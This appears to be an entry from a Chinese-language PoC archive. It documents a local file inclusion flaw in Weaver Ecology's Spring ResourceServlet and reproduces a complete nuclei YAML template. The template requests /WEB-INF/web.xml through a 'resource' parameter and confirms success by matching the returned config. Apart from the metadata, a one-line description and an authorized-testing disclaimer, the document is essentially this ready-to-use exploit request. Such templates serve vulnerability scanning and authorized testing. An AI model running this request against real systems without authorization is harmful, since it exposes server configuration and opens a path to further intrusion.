---
title: 'ecology-springframework-directory-traversal: Ecology Springframework - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ecology Springframework
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-springframework-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/4GeHlu_U_YRZteO4p3Jw6gYCrHdJ0mjjsvyNQ1kaYFu54O8wPMBH54ToEwvokfonTd1exGREWIKUCTyosTBKMuT8Ig7VVJNi2d3T-CeIsGAEBtUiSgUYmmhVEHBk13dHzF_w
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-springframework-directory-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17677300.html
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://cve.imfht.com/poc_detail/3c43f75a5eb6f8700c03c848ab96b8ad48999deb
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/myh0st/scripts/blob/master/poc-yaml-ecology-springframework-directory-traversal.py
---

# ecology-springframework-directory-traversal: Ecology Springframework - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4GeHlu_U_YRZteO4p3Jw6gYCrHdJ0mjjsvyNQ1kaYFu54O8wPMBH54ToEwvokfonTd1exGREWIKUCTyosTBKMuT8Ig7VVJNi2d3T-CeIsGAEBtUiSgUYmmhVEHBk13dHzF_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ecology Springframework
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology Springframework is vulnerable to local file inclusion.

## PoC

```yaml
id: ecology-springframework-directory-traversal

info:
  name: Ecology Springframework - Local File Inclusion
  author: princechaddha
  severity: high
  description: Ecology Springframework is vulnerable to local file inclusion.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: ecology,springframework,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/weaver/org.springframework.web.servlet.ResourceServlet?resource=/WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<url-pattern>/weaver/"
        part: body
# digest: 4a0a0047304502205f6c7efd01bc3cecc1e8c97c2791f32504dc5b09e24e67aff5d7d3af26e1bcb9022100a01dbf76b574c6627241262acd4c4a2094b50422b3bc955c72c6442c9fe47df7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-springframework-directory-traversal-ecology-springframework-local-file-inclusion.yaml`](../../pocs/2025/2025_ecology-springframework-directory-traversal-ecology-springframework-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-springframework-directory-traversal.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-springframework-directory-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17677300.html
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://cve.imfht.com/poc_detail/3c43f75a5eb6f8700c03c848ab96b8ad48999deb
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/myh0st/scripts/blob/master/poc-yaml-ecology-springframework-directory-traversal.py
